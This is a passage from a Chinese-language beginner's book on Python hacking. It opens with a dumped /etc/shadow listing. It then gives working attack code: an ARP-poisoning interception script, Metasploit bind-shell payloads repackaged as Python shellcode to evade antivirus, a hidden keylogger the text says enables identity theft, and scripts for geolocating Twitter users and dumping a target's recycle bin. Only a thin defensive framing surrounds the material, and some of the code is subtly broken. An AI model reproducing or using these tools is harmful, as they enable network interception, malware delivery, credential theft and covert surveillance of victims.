root:$2y$07$nGdScSs1tKqKUgP8FaLc8hf1Vlm09mGex.sd/gLu/hV6SAu/MZdeoYob808GPF55JzUeM5n5FQr2A:13779:0:99999:7:::
daemon:*:15775:0:99999:7:::
bin:*:15775:0:99999:7:::
sys:*:15775:0:99999:7:::
sync:*:15775:0:99999:7:::
games:*:15775:0:99999:7:::
man:*:15775:0:99999:7:::
lp:*:15775:0:99999:7:::
mail:*:15775:0:99999:7:::
news:*:15775:0:99999:7:::
uucp:*:15775:0:99999:7:::
proxy:*:15775:0:99999:7:::
www-data:*:15775:0:99999:7:::
backup:*:15775:0:99999:7:::
list:*:15775:0:99999:7:::
irc:*:15775:0:99999:7:::
gnats:*:15775:0:99999:7:::
nobody:*:15775:0:99999:7:::
systemd-network:*:15775:0:99999:7:::
systemd-resolve:*:15775:0:99999:7:::
messagebus:*:15775:0:99999:7:::
_apt:*:15775:0:99999:7:::
uuidd:*:15775:0:99999:7:::
dnsmasq:*:15775:0:99999:7:::
sshd:*:15775:0:99999:7:::
polkitd:*:15775:0:99999:7:::
saned:*:15775:0:99999:7:::
usbmux:*:15775:0:99999:7:::
rtkit:*:15775:0:99999:7:::
debian-tor:*:15775:0:99999:7:::
pulse:*:15775:0:99999:7:::
colord:*:15775:0:99999:7:::
geoclue:*:15775:0:99999:7:::
hplip:*:15775:0:99999:7:::

[root@192.168.56.101:22] sudo cat /etc/shadow
```

你将看到，你已经能够控制所有你有权访问的机器。

### 抓取需要登录凭据的网站

如果你想从网站中挖掘数据，你会发现首先需要登录才能访问想要的任何信息。这意味着，为了获得所需的数据，你首先需要提取登录目标网站所需的所有详细信息。

#### 研究目标网站

场景如下：你想从 bitbucket 网站抓取数据，可以通过登录 bitbucket.org/account/signin 访问。由于它提示你提供用户凭据，你无法进入网站并挖掘想要的信息。如你所料，你需要构建一个字典，用于输入登录详细信息。

为了找出需要输入的凭据，你需要检查“用户名或电子邮件”字段的元素。你可以通过右键单击该字段，然后选择“检查元素”来完成此操作。

```
<input type="text" class="text long-field" id="id_username" name="username" autofocus="autofocus">
```

对密码字段执行相同操作：

```
<input type="password" id="id_password" class="password long-field" name="password">
```

现在，你应该意识到在字典中使用“username”和“password”作为键，相应的凭据作为值。

接下来，搜索页面源中隐藏的、标记为“csrfmiddlewaretoken”的 input 标签，它将提供键和值：

```
<input type="hidden" name="csrfmiddlewaretoken" value="Mcdx3S8Q9ERyyoPiu6Ak8CR080CYTP=">
```

#### 创建你的代码

现在你已了解要求，可以创建构建字典所需的程序：

```
1 import requests
2 from lxml import html
3
4 USERNAME = "*USERNAME*"
5 PASSWORD = "*PASSWORD*"
6
7 LOGIN_URL = "https://bitbucket.org/account/signin/next/"
8 URL = "https://bitbucket.org/dashboard/overview"
9
10 def main():
11     session_requests = requests.session()
12
13     # Get login csrf token
14     result = session_requests.get(LOGIN_URL)
15     tree = html.fromstring(result.text)
16     authenticity_token = list(set(tree.xpath("//input[@name='csrfmiddlewaretoken']/@value")))[0]
17
18     # Create payload
19     payload = {
20         "username": USERNAME,
21         "password": PASSWORD,
22         "csrfmiddlewaretoken": authenticity_token
23     }
24
25     # Perform login
26     result = session_requests.post(LOGIN_URL, data = payload, headers = dict(referer = LOGIN_URL))
27
28     # Scrape url
29     result = session_requests.get(URL, headers = dict(referer = URL))
30     tree = html.fromstring(result.content)
31     bucket_names = tree.xpath("//div[@class='repo-list--repo']/a/text()")
32
33     print(bucket_names)
34
35 if __name__ == "__main__":
36     main()
```

将此另存为 login_scraper.py，然后在解释器提示符下运行它以获取所需的凭据。

## 第 10 章：使用 Python 理解攻击

黑客攻击不仅仅是发起攻击——了解黑帽黑客如何发起目标攻击并渗透其目标系统，将使你明白如何利用新获得的知识来防止自己的系统易受其攻击。




### 从推文中了解用户位置

如果你一直在使用 Twitter，你可能会认为你发布的更新完全是随机的；然而，事实是你在为你撰写的推文遵循一个非正式的公式。通常，这个公式包括另一个 Twitter 用户的名字，用来告诉你的推文是指向谁的，以及你的推文文本，还有你选择的标签。你的推文中还包含其他数据，这些数据可能在推文正文中不可见，例如你想分享的图片或位置。对黑客来说，你推文中的所有信息都包含在编写攻击时会很重要的东西——当你想一想，你正在泄露你感兴趣的人的信息，你和你的朋友可能感兴趣的链接，以及你可能想了解的趋势。图片，尤其是位置图片，会成为用户个人资料的附加细节，例如可能表明目标人士可能去吃早餐的地方。

如果你想匿名获取详细信息来检索所有这些信息，你可以使用以下代码：

```
import json
import urllib
import optparse
from anonBrowser import *
def get_tweets(handle):
    query = urllib.quote_plus('from:' + handle +
        ' since:2009-01-01 include:retweets')
    tweets = []
    browser = anonBrowser()
    browser.anonymize()
    response = browser.open('http://search.twitter.com/search?q=' + query)
    json_objects = json.load(response)
    for result in json_objects['results']:
        new_result = {}
        new_result['from_user'] = result['from_user_name']
        new_result['geo'] = result['geo']
        new_result['tweet'] = result['text']
        tweets.append(new_result)

return tweets

def load_cities(cityFile):
    cities = []
    for line in open(cityFile).readlines():
        city = line.strip('\n').strip('\r').lower()
        cities.append(city)

    return cities

def twitter_locate(tweets, cities):
    locations = []
    locCnt = 0
    cityCnt = 0
    tweetsText = ""
    for tweet in tweets:
        if tweet['geo'] != None:
            locations.append(tweet['geo'])
            locCnt += 1
        tweetsText += tweet['tweet'].lower()

    for city in cities:
        if city in tweetsText:
            locations.append(city)
            cityCnt += 1

    print "[+] Found " + str(locCnt) + " locations via Twitter API and " + str(cityCnt) + " locations from text search."
    return locations

def main():
    parser = optparse.OptionParser('usage %prog ' +
    '-u <twitter handle> [-c <list of cities>]')

    parser.add_option('-u', dest='handle', type='string',
    help='specify twitter handle')

    parser.add_option('-c', dest='cityFile', type='string',
    help='specify file containing cities to search')

    (options, args) = parser.parse_args()

    handle = options.handle
    cityfile = options.cityFile

    if (handle == None):
        print parser.usage
        exit(0)

    cities = []
    if (cityFile != None):
        cities = load_cities(cityFile)

    tweets = get_tweets(handle)
    locations = twitter_locate(tweets, cities)

    print "[+] Locations: " + str(locations)

if __name__ == '__main__':
    main()
```

现在，你可以通过创建一个举办大联盟球队的城市列表来测试这个脚本。之后，你可以抓取 Washington Nationals 和 Boston Red Sox 的 Twitter 账户。你的脚本将如下所示：

```
recon:~# cat mlb-cities.txt | more
baltimore
boston
chicago
cleveland
detroit
<..SNIPPED..>
recon:~# python twitterGeo.py -u redsox -c mlb-cities.txt
[+] Found 0 locations via Twitter API and 1 locations from text
search.
[+] Locations: ['toronto']
recon:~# python twitterGeo.py -u nationals -c mlb-cities.txt
[+] Found 0 locations via Twitter API and 1 locations from text
search.
[+] Locations: ['denver']
```

当你的脚本返回上述结果时，你可能会推断这些球队正在从他们所在的地方实时发推。从这个输出中，你可能会推断 Red Sox 正在多伦多比赛，而 Nationals 正在丹佛。

#### 将 IP 地址匹配到物理位置

大多数时候，人们愿意在社交媒体网站上发布他们心中所想，或使用他们可以下载的在线工具进行攻击，认为他们永远不必为自己的行为承担后果。虽然大多数固执却缺乏经验的黑客和网络喷子认为他们可以隐藏在假账号后面来隐藏身份，但你可以证明这些人并不像他们想象的那么匿名。事实上，有几种方法可以使用 Python 库和第三方模块，根据用户的 IP 地址来揭露其位置和身份。

例如，你怀疑你的系统正在被另一个黑客攻击，并且注意到你的开放端口正被某个特定的 IP 地址嗅探。一旦你意识到这种潜在攻击，你想做的就是识别该 IP 地址的位置并将其报告给当局。Python 可以使用类似于本节将要讨论的脚本来帮助你做到这一点。

在此示例中，你将使用可在 http://www.maxmind.com/app/geolitecity 免费获得的数据库。使用这个免费数据库，你将致力于编写代码，将列表中找到的 IP 地址与城市匹配。为此，下载免费数据库，解压缩它，并将其发送到位置 /opt/GeoIP/Geo.dat。

一旦你能够下载 GeoCityLite 数据库，你就能够分析 IP 地址，定位到国家名称、州、邮政编码以及大致的经度和纬度。为了使工作更容易，你可以使用一个专门用于分析此数据库的 Python 库。

```
import pygeoip
gi = pygeoip.GeoIP('/opt/GeoIP/Geo.dat')
def printRecord(tgt):
    rec = gi.record_by_name(tgt)
    city = rec['city']
    region = rec['region_name']
    country = rec['country_name']
    long = rec['longitude']
    lat = rec['latitude']
    print '[*] Target: ' + tgt + ' Geo-located. '
    print '[+] ' + str(city) + ', ' + str(region) + ', ' + str(country)
    print '[+] Latitude: ' + str(lat) + ' , Longitude: ' + str(long)
tgt = '173.255.226.98'
printRecord(tgt)
```

当你运行此脚本时，你将能够看到类似这样的数据：

```
analyst$ python printGeo.py
[*] Target: 173.255.226.98 Geo-located.
[+] Jersey City, NJ, United States
[+] Latitude: 40.7265, Longitude: -74.0621
```

#### 使用 Dpkt 解析数据包

到这一点，你了解分析数据包有多么重要——你不仅想要分析来自另一台计算机的数据包以了解另一个用户的活动，还想了解其他人将如何处理他们从你的计算机观察到的数据包。在这个技巧中，你将学习如何分析网络捕获，并使用名为 Dpkt 的工具检查每个数据包的协议层。

```
import dpkt
import socket
def printPcap(pcap):
    for (ts, buf) in pcap:
        try:
            eth = dpkt.ethernet.Ethernet(buf)
            ip = eth.data
            src = socket.inet_ntoa(ip.src)
            dst = socket.inet_ntoa(ip.dst)
            print '[+] Src: ' + src + ' --> Dst: ' + dst
        except:
            pass
def main():
    f = open('geotest.pcap')
    pcap = dpkt.pcap.Reader(f)
    printPcap(pcap)
if __name__ == '__main__':
    main()
```

当你运行此脚本时，你将能够找到源 IP 地址和目标 IP 地址：

```
analyst# python printDirection.py
[+] Src: 110.8.88.36 --> Dst: 188.39.7.79
[+] Src: 70.38.166.8 --> Dst: 21.133.59.224
[+] Src: 153.117.22.11 --> Dst: 138.88.201.132
[+] Src: 1.103.102.4 --> Dst: 5.246.3.148
[+] Src: 166.123.95.157 --> Dst: 219.173.149.77
[+] Src: 8.155.194.116 --> Dst: 215.60.119.128
[+] Src: 133.115.139.226 --> Dst: 137.153.2.196
[+] Src: 217.30.118.1 --> Dst: 63.77.163.212
[+] Src: 57.70.59.157 --> Dst: 89.233.181.180
```

接下来你想做的是将这些 IP 地址与物理位置匹配。你可以通过创建一个名为 retGeoStr() 的附加函数来改进你刚刚创建的脚本，该函数将为你的代码能够定位的 IP 地址提供物理位置。在此示例中，你将能够为每个 IP 地址找到三位国家代码和城市，然后让代码显示此信息。以防该函数提示异常，请通过提供一条指示该地址未注册的消息来处理它。这将使你能够处理所有未包含在 GeoLiteCity 中的地址。




你之前下载的数据库或私有地址的实例。

```python
import dpkt, socket, pygeoip, optparse
gi = pygeoip.GeoIP('opt/GeoIP/Geo.dat')
def retGeoStr(ip):
    try:
        rec = gi.record_by_name(ip)
        city = rec['city']
        country = rec['country_code3']
        if city != '':
            geoloc = city + ', ' + country
        else:
            geoloc = country
            return geoloc
    except:
        return "Unregistered"
```

一旦你能够将 retGeoStr 函数添加到你之前制作的脚本中，你就能创建一个良好的数据包分析工具包，从而查看你想要研究的数据包的物理目的地。你的最终代码应该如下所示：

```python
import dpkt
import socket
import pygeoip
import optparse
gi = pygeoip.GeoIP('opt/GeoIP/Geo.dat')
def retGeoStr(ip):
    try:
        rec = gi.record_by_name(ip)
        city = rec['city']
        country = rec['country_code3']
        if city != "":
            geoloc = city + ', ' + country
        else:
            geoloc = country
            return geoloc
    except Exception, e:
        return "Unregistered"
```

```python
def printPcap(pcap):
    for (ts, buf) in pcap:
        try:
            eth = dpkt.ethernet.Ethernet(buf)
            ip = eth.data
            src = socket.inet_ntoa(ip.src)
            dst = socket.inet_ntoa(ip.dst)
            print '[+] Src: ' + src + ' --> Dst: ' + dst \
                + retGeoStr(src) + retGeoStr(src) + ' --> Dst: ' \
                + retGeoStr(dst)
        except:
            pass
```

```python
def main():
    parser = optparse.OptionParser('usage%prog -p <pcap file>')
    parser.add_option('-p', dest='pcapFile', type='string',\
                      help='specify pcap filename')
    (options, args) = parser.parse_args()
    if options.pcapFile == None:
        print parser.usage
        exit(0)
    pcapFile = options.pcapFile
    f = open(pcapFile)
    pcap = dpkt.pcap.Reader(f)
    printPcap(pcap)
if __name__ == '__main__':
    main()
```

你的脚本运行时效果如下：

```
analyst@ python geoPrint.py -p geotest.pcap
[+] Src: 110.8.88.36 --> Dst: 108.39.7.79
[+] Src: KOR --> Dst: London, GBR
[+] Src: 28.38.166.8 --> Dst: 21.133.59.224
[+] Src: Columbus, USA --> Dst: Columbus, USA
[+] Src: 153.117.22.211 --> Dst: 138.88.201.132
[+] Src: Wichita, USA --> Dst: Hollywood, USA
[+] Src: 1.103.102.104 --> Dst: 5.246.3.148
[+] Src: KOR --> Dst: Unregistered
[+] Src: 162.123.95.157 --> Dst: 219.173.149.77
[+] Src: Washington, USA --> Dst: Kawabe, JPN
[+] Src: 8.155.194.116 --> Dst: 215.60.119.128
[+] Src: USA --> Dst: Columbus, USA
[+] Src: 133.115.139.226 --> Dst: 137.153.2.196
[+] Src: JPN --> Dst: Tokyo, JPN
[+] Src: 217.30.118.1 --> Dst: 63.77.163.212
[+] Src: Edinburgh, GBR --> Dst: USA
[+] Src: 57.70.59.157 --> Dst: 89.233.181.180
[+] Src: Endeavour Hills, AUS --> Dst: Prague, CZE
```

基于这些结果，你知道你正在分析的流量被路由到世界各地。既然你意识到你的数据可能被路由到太多不同的计算机，你就产生了需要通过保护端口来改善安全性的想法。

### 使用 Python 进行 ARP 中毒攻击

如果你是一名黑客，你想要确保的事情之一就是你的匿名性。你会想要确保你的位置无法追踪，这是因为有很多原因。出于练习白帽黑客攻击的目的，你会想要了解程序员如何掩盖他们的位置，尤其是在执行侦察攻击或 DoS 攻击时，这些攻击使用互联网协议，并且你要不时检查你的流量，看看你的活动是否被未知 IP 地址监听。同时，你可能还希望通过隐藏你的位置来保护自己免受黑帽黑客的攻击。

对于黑帽黑客来说，IP 欺骗基本上允许他们在执行攻击时隐藏身份和位置。这样做还允许他们冒充另一台计算机系统，并击败可能基于其 IP 地址要求身份验证的现有安全措施。

利用伪造 IP 的攻击之一称为 ARP 欺骗，它涉及在目标局域网上发送虚假的地址解析协议（ARP）消息。当成功执行时，攻击者的 MAC 地址会获得目标网络上授权计算机的 IP 地址。这将允许攻击者修改或停止所有流量，或拦截通过网络发送的数据。使用以下代码，你可以捕获所有路由到目标机器的数据包，这意味着你可以看到目标用户发送的所有信息，从而让你查看未受任何形式加密保护的私密通信。

#### 查找目标机器的信息

要了解如何攻击你的目标，你需要检查你想要攻击的机器上的 ARP 缓存。要检查 Windows 机器上的 ARP 缓存，请参考此示例：

```
C:\Users\Clare> ipconfig
Windows IP Configuration
Wireless LAN adapter Wireless Network Connection:
Connection-specific DNS Suffix . : gateway.pace.com
Link-local IPv6 Address . . . . . : fe80::34a0:48ed:579:a3d9%11
IPv4 Address. . . . . . . . . . . : 172.16.1.71
Subnet Mask . . . . . . . . . . . : 255.255.255.0
Default Gateway . . . . . . . . . : 172.16.1.254
```

```
C:\Users\Clare> arp -a
Interface: 172.16.1.71 — 0xb
```

| Internet Address | Physical Address | Type |
|---|---|---|
| 172.16.1.254 | 3c-ea-4f-2b-41-f9 | 动态 |
| 172.16.1.255 | ff-ff-ff-ff-ff-ff | 静态 |
| 224.0.0.22 | 01-00-5e-00-00-16 | 静态 |
| 224.0.0.251 | 01-00-5e-00-00-fb | 静态 |
| 224.0.0.252 | 01-00-5e-00-00-fc | 静态 |
| 255.255.255.255 | ff-ff-ff-ff-ff-ff | 静态 |

你会注意到目标的默认网关 IP 地址是 172.16.1.254，并且有一个带有 MAC 地址 3c-ea-4f-2b-41-f9 的 ARP 缓存条目。请记住这一点，以便在攻击进行时检查 ARP 缓存，并验证你已更改与网关对应的 MAC 地址。

#### 编写攻击代码

既然你知道了目标的 IP 地址和网关，现在可以创建你的代码了。你的代码应该如下所示：

```python
from scapy.all import *
import os
import sys
import threading
import signal
interface = "en1"
target_ip = "172.16.1.71"
gateway_ip = "172.16.1.254"
packet_count = 1000
#### set our interface
conf.iface = interface

#### turn off output
conf.verb = 0
print "[*] Setting up %s" % interface
gateway_mac = get_mac(gateway_ip)
if gateway_mac is None:
    print "[!!!] Failed to get gateway MAC. Exiting."
    sys.exit(0)
else:
    print "[*] Gateway %s is at %s" % (gateway_ip,gateway_mac)
    target_mac = get_mac(target_ip)
    if target_mac is None:
        print "[!!!] Failed to get target MAC. Exiting."
        sys.exit(0)
    else:
        print "[*] Target %s is at %s" % (target_ip,target_mac)

#### start poison thread
poison_thread = threading.Thread(target = poison_target, args =
    (gateway_ip, gateway_mac,target_ip,target_mac))
poison_thread.start()

try:
    print "[*] Starting sniffer for %d packets" % packet_count
    bpf_filter = "ip host %s" % target_ip
    packets = sniff(count=packet_count,filter=bpf_filter,iface=interface)
    # write out the captured packets
    wrpcap('arper.pcap',packets)
    # restore the network
    restore_target(gateway_ip,gateway_mac,target_ip,target_mac)
except KeyboardInterrupt:
    # restore the network
    restore_target(gateway_ip,gateway_mac,target_ip,target_mac)
    sys.exit(0)
```

#### 编写中毒代码

上面的代码通过使用 get_mac 函数输入目标 IP 地址及其对应的 MAC 地址来设置你的攻击。你还设置了一个数据包嗅探器，将捕获目标机器的流量。你需要做的就是将这些数据包写入 PCAP 文件，以便以后使用 Wireshark 工具打开，或者使用图像雕刻脚本。完成后，你可以调用 restore_target 函数，它将允许你将网络恢复到攻击发生前的原始状态。

既然你能够设置攻击，现在你已经准备好编写 ARP 中毒代码了。将以下代码放在你之前读过的代码块上方：

```python
def restore_target(gateway_ip,gateway_mac,target_ip,target_mac):
    # slightly different method using send
    print "[*] Restoring target..."
    send(ARP(op=2, psrc=gateway_ip, pdst=target_ip,
        hwdst="ff:ff:ff:ff:ff:ff",hwsrc=gateway_mac),count=5)
    send(ARP(op=2, psrc=target_ip, pdst=gateway_ip,
        hwdst="ff:ff:ff:ff:ff:ff",hwsrc=target_mac),count=5)
    # signals the main thread to exit
```



os.kill(os.getpid(), signal.SIGINT)
def get_mac(ip_address):
    responses, unanswered = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address),
                                timeout=2, retry=10)
    # return the MAC address from a response
    for s, r in responses:
        return r[Ether].src
    return None

def poison_target(gateway_ip, gateway_mac, target_ip, target_mac):
    poison_target = ARP()
    poison_target.op = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst = target_mac
    poison_gateway = ARP()
    poison_gateway.op = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst = gateway_mac
    print "[*] Beginning the ARP poison. [CTRL-C to stop]"
    while True:
        try:
            send(poison_target)
            send(poison_gateway)
            time.sleep(2)
        except KeyboardInterrupt:
            restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
            print "[*] ARP poison attack finished."
            return

## 第 11 章：可尝试的其他巧妙技巧

### 防止被防病毒软件检测

防病毒软件旨在检测系统中的可疑文件，例如病毒和恶意软件。但是，能够修改恶意软件的内容将使您能够绕过防病毒检测。

在本技巧中，您将学习如何使用名为 Metasploit 的 Kali Linux 组件创建恶意代码。该程序可以生成恶意软件，但大多数防病毒公司在将此软件编写的内容原样释放到计算机时，可以轻松识别其内容。为了创建防病毒软件无法拦截的恶意软件，您需要使用软件对将要创建的恶意软件进行调整。

### 创建您的恶意程序

启动 Kali Linux 并打开终端。运行此命令：

```
msfpayload -l | more
```

这样做将显示您可使用的漏洞利用，例如以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_83_0.png)

如果要绑定 shell 以创建端口监听器、在目标端口执行命令并创建自己的远程控制，请在 Kali Linux 终端中输入以下命令：

```
msfpayload windows/shell_bind_tcp X > shell.exe
```

```
ls -l shell.exe
```

您将得到以下输出，显示 Metasploit 已创建名为 shell.exe 的可执行文件，即您的恶意软件：

![](img/e2503b888eca150d659fb479fe9e4b80_83_1.png)

当然，任何明智的防病毒软件都会意识到这是一个不安全的文件，可能会危及目标计算机。

### 测试您的恶意软件

要查看您创建的 .exe 文件是否被识别为恶意软件，请通过 USB、电子邮件将其传输到安装有防病毒程序的另一台计算机，或将其拖到桌面上进行复制。几乎立即，已安装的防病毒软件就会捕获它，并像这样检测它：

![](img/e2503b888eca150d659fb479fe9e4b80_84_0.png)

现在，如果您要关闭防病毒软件并运行恶意软件，命令行将显示类似以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_84_1.png)

发生这种情况时，您可以使用另一台计算机实际控制安装了恶意软件的 Windows 机器。

要停止恶意软件，请在任务管理器中结束 shell.exe 文件或重启 PC。

### 使用 Python 编辑恶意软件

由于您的防病毒程序可以检测到您创建的恶意软件，您需要编辑恶意软件代码，以便绕过计算机的安全性。为此，请启动 Kali Linux 并在终端中输入以下命令字符串：

```
msfpayload windows/shell_bind_tcp C
```

您将看到先前运行的漏洞利用代码以十六进制代码形式显示。您需要做的是将此代码编译为 .exe 文件。为此，您只需在 Kali Linux 终端中输入以下命令字符串：

```
msfpayload windows/shell_bind_tcp C > shell
```

```
ls -l shell.py
```

输入此代码后，Kali Linux 将生成如下所示的文件：

![](img/e2503b888eca150d659fb479fe9e4b80_84_2.png)

此代码为 C 语言编写，这意味着您需要添加一些行。为此，请在 Kali Linux 终端中输入以下命令字符串：

```
nano shell.py
```

您将获得一个带有以下代码的文本编辑器：

![](img/e2503b888eca150d659fb479fe9e4b80_85_0.png)

导入系统库代码，以便从 Python 运行 C 程序。为此，请在代码开头添加以下行：

```
from ctypes import *
```

在初始十六进制代码行开头添加以下内容：

```
shellcode = (
```

之后，删除以下行：

```
unsigned char buf[]
```

您在 nano 文本编辑器中的代码应显示如下：

![](img/e2503b888eca150d659fb479fe9e4b80_86_0.png)

向下滚动并找到脚本末尾附近的分号。在其前面添加一个右括号。之后，在代码末尾添加以下行：

```
memorywithshell = create_string_buffer(shellcode, len(shellcode))
shell = cast(memorywithshell, CFUNCTYPE(c_void_p))
shell()
```

这样做后，您的屏幕上应该会出现以下内容：

![](img/e2503b888eca150d659fb479fe9e4b80_86_1.png)

要保存文件，请按 Ctrl + X，然后在提示符处按 Y。按 Enter 继续保存修改后的文件。

### 编译恶意软件并运行它

要运行修改后的恶意软件，您需要先对其进行编译。为此，请打开命令提示符，然后运行以下命令字符串：

```
pyinstaller --onefile --noconsole shell.py
```

这将创建一个名为“dist”的新文件夹。该文件夹内将包含名为 shell.exe 的修改后的恶意软件。要运行恶意软件，您只需打开文件夹并双击 shell.exe 文件即可。

Windows 防火墙可能会阻止程序的一些功能，因为它将尝试连接到远程服务器。通过选择“允许访问”来绕过该限制。之后，打开命令提示符，然后运行：

```
netstat -an | findstr 4444
```

这将显示一个监听端口，如下所示：

![](img/e2503b888eca150d659fb479fe9e4b80_87_0.png)

要停止监听器，只需打开任务管理器并结束名为 shell.exe 的进程即可。

使用您的防病毒软件检查您刚刚创建的恶意软件是否仍可被检测到。它应该能够绕过大多数已知的防病毒程序。

### 检索回收站中的已删除项目

如您已知，Windows 操作系统中的回收站用作特殊文件夹，用于存储用户删除的文件。这些文件被标记为从硬盘擦除，但并未实际删除。在较旧的 Windows 操作系统（Windows 98 及更早版本）中，这些文件存储在 C:\Recycled 目录中，而随后直到 Windows XP 的操作系统将这些文件存储在名为 C:\Recycler 的目录中。如果您使用的是 Windows 7 和 Vista，则您的文件存储在名为 C:\$Recycle.Bin 的目录中。

如果您清空了回收站，可能会认为移动到那里的所有文件都已完全消失。但是，在某些情况下，您可能希望恢复从回收站意外删除的文件，或者您可能希望进行“垃圾桶潜水”以恢复从目标计算机删除的重要文档。此代码将帮助您完成所有这些操作。

#### 创建模块以帮助查找已删除的文件

当然，您会希望编写一个与操作系统无关的脚本，这样它在黑进不同操作系统时会很有用。为此，您需要编写一个函数，该函数将针对操作系统中所有可能包含已删除文件的目录进行测试，然后返回包含您希望利用的操作系统上存在的目录的信息：

```
import os
def returnDir():
    dirs=["C:\\Recycler\\","C:\\Recycled","C:\\$Recycle.Bin\\"]
    for recycle in dirs:
        if os.path.isdir(recycleDir):
            return recycleDir
    return None
```

一旦您成功找到目标回收站目录，接下来要做的就是查看其内容。查看找到的目录：

```
C:\>RECYCLER\dir /a
 Volume in drive C has no label.
 Volume Serial Number is BB2A-6E93
 Directory of C:\RECYCLER
04/12/2011  09:24 AM    <DIR>          .
04/12/2011  09:24 AM    <DIR>          ..
04/12/2011  09:24 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-1005
04/12/2011  09:20 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-500
            0 File(s)              0 bytes
            4 Dir(s)  30,700,670,976 bytes free
```

您会注意到以 500 或 1005 结尾的字符串 S-1-5-21-1275210071-1715567821-725345543-。这些字符串代表目标机器上的用户帐户。现在，您需要识别这些用户帐户，并找出您希望从中检索已删除项目的用户帐户。





### 检查用户 ID

要解码您之前找到的 SID 字符串，需要访问 Windows 注册表，并将字符串与用户名匹配。您可以使用以下注册表项查找相关信息：

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProfileList\<SID>\ProfileImagePath

打开命令提示符，输入“reg query”，将出现以下结果：

```
C:\RECYCLER>reg query
"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\
ProfileList\S-1-5-21-1275210071-1715567821-725345543-1005" /v
ProfileImagePath

! REG.EXE VERSION 3.0

HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows
NT\CurrentVersion\ProfileList\S-1-5-21-1275210071-1715567821-
725345543-1005
ProfileImagePath    REG_EXPAND_SZ    %SystemDrive%Documents and Settings\alex
```

解码用户名后，您需要创建一个函数，将 SID 转换为用户名。这样，在从回收站恢复已删除项目时，您就能获取更多有用信息。

```
from _winreg import *
def sid2user(sid):
    try:
        key = OpenKey(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\ProfileList" \
            + "\\" + sid)
        (value, type) = QueryValueEx(key, 'ProfileImagePath')
        user = value.split('\\')[-1]
        return user
    except:
        return sid
```

此函数将打开注册表以检查 ProfileImagePath 键，搜索其值，然后返回目标用户路径中反斜杠后找到的名称。

现在，是时候将完整代码组合在一起，以揭示回收站中仍然存在的所有文件。完整代码如下：

```
import os
import optparse
from _winreg import *
def sid2user(sid):
    try:
        key = OpenKey(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\ProfileList" \
            + "\\" + sid)
        (value, type) = QueryValueEx(key, 'ProfileImagePath')
        user = value.split('\\')[1]
        return user
    except:
        return sid

def returnDir():
    dirs=["C:\\Recycler\\","C:\\Recycled\\","C:\\$Recycle.Bin\\"]
    for recycleDir in dirs:
        if os.path.isdir(recycleDir):
            return recycleDir
    return None

def findRecycled(recycleDir):
    dirlist = os.listdir(recycleDir)
    for sid in dirlist:
        files = os.listdir(recycleDir + sid)
        user = sid2user(sid)
        print '\n* Listing Files For User: ' + str(user)
        for file in files:
            print '[+] Found File: ' + str(file)

def main():
    recycledDir = returnDir()
    findRecycled(recycledDir)

if __name__ == '__main__':
    main()
```

在示例目标机器上运行此代码时，您会发现脚本找到了两个用户：Administrator 和 alex。您还可以看到一些可能想要检索的已删除文件：

```
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\>python dumpRecycleBin.py

[*] Listing Files For User: alex
[+] Found File: Notes_on_removing_MetaData.pdf
[+] Found File: ANOMOPS_The_Press_Release.pdf
[+] Found File: For User: Administrator
[+] Found File: 192.168.13.1-router-config.txt
[+] Found File: Room_Combinations.xls
C:\Documents and Settings\John\Desktop>
```

### 使用 Python 创建键盘记录器

键盘记录，也称为键盘捕获或按键记录，是黑客用来在受害者不知情的情况下记录键盘上按键的一种技术。通过记录这些按键，黑客可以解读目标用户如何与计算机交互。这意味着，使用键盘记录器，您基本上可以访问受害者在键盘上输入的几乎所有内容，其中包括用户名、密码、信用卡号码等敏感数据。创建一个高效的键盘记录器将使您能够方便地窃取他人身份，尤其是当您的记录器保持未被检测到时。

尽管键盘记录器对任何用户都可能构成巨大危险，但使用 Python 制作它们却出奇地容易。本节将教授的代码是一种不依赖硬件且会在后台持续运行的键盘记录器，这会阻止目标用户发现它。

#### 打开编辑器

打开 IDLE 或您选择的任何文本编辑器。在新建脚本窗口中，输入以下代码：

```
import pyhook, pythoncom, sys, logging
#### feel free to set the file_log to a different file name/location
file_log = 'keyloggeroutput.txt'
def OnKeyboardEvent(event):
    logging.basicConfig(filename=file_log, level=logging.DEBUG, format="%(message)s")
    chr(event.Ascii)
    logging.log(10,chr(event.Ascii))
    return True
hooks_manager = pyHook.HookManager()
hooks_manager.KeyDown = OnKeyboardEvent
hooks_manager.HookKeyboard()
pythoncom.PumpMessages()
```

#### 测试创建的文件

将代码另存为 keylogger.py，然后按 Ctrl + R 运行该文件。键盘记录器将在后台继续运行，并将按键记录到 keyloggeroutput.txt 文件中。

要停止记录，请打开任务管理器并结束所有正在运行的 Python 任务和程序。

## 结论

到此，您可能已经了解如何使自己的计算机系统和网络更安全——仅仅执行本书中给出的一些示例代码，就会让您意识到，犯罪黑客可利用的漏洞实在太多，他们利用这些漏洞攻击目标计算机。然而，您的新知识可以防止您成为这些黑客的受害者，并让您始终领先十步。既然您已经读完了这本 Python 黑客入门指南，接下来您只需通过改进开源脚本并创建可与其他信息安全爱好者分享的程序来磨练技能即可。

既然您更了解犯罪黑客如何使用 Python 进行攻击，就可以将这些知识精细化，开发出能够缓解这些攻击的程序。请注意，此处讨论的黑客工具也可以帮助您发现黑客可能利用的自身漏洞。既然您能够使用许多高级黑客如今所使用的同一种编程语言，您就有机会通过更好的脚本和程序阻止他们，并且也可以将这些脚本和程序分享给您的网络。

如果您喜欢阅读这本书，并相信自己因此成为了一名更好的黑客，请花点时间将此书分享给黑客同行，并在 Amazon.com 上告诉其他读者。我期待尽快收到您的来信！

## 附加内容：《Python 3 入门》预览

